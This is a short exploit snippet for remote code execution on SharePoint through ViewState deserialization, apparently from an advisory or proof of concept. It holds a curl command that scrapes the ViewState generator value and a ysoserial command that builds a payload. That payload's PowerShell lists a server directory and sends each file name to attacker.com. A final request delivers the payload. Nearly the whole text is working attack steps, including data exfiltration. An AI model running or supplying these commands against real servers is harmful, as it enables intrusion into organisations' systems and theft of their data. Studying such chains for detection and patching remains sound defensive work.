# command to get the <VIEWSTATE_GENERATOR> via any public available SharePoint page, like start.aspx
curl -s https://target.com/_layouts/15/start.aspx | grep -oP '__VIEWSTATEGENERATOR" value="\K[^"]+'
# example malicious Powershell viewstate payload that the adversary can utilize as RCE to list a dir
ysoserial.exe -p ViewState -g TypeConfuseDelegate \
-c "powershell -nop -c \"dir 'C:\Program Files\Common Files\Microsoft Shared\Web Server Extensions\15\TEMPLATE\LAYOUTS' | % { Invoke-WebRequest -Uri ('http://attacker.com/?f=' + [uri]::EscapeDataString($_.Name)) }\"" \
--generator="<VIEWSTATE_GENERATOR>" \
--validationkey="<VALIDATION_KEY>" \
--validationalg="<VALIDATION_ALG>" \
--islegacy \
--minify
# finally, by adding the generated token to any request, the command is executed (RCE)
curl http://target/_layouts/15/success.aspx?__VIEWSTATE=<YSOSERIAL_GENERATED_PAYLOAD>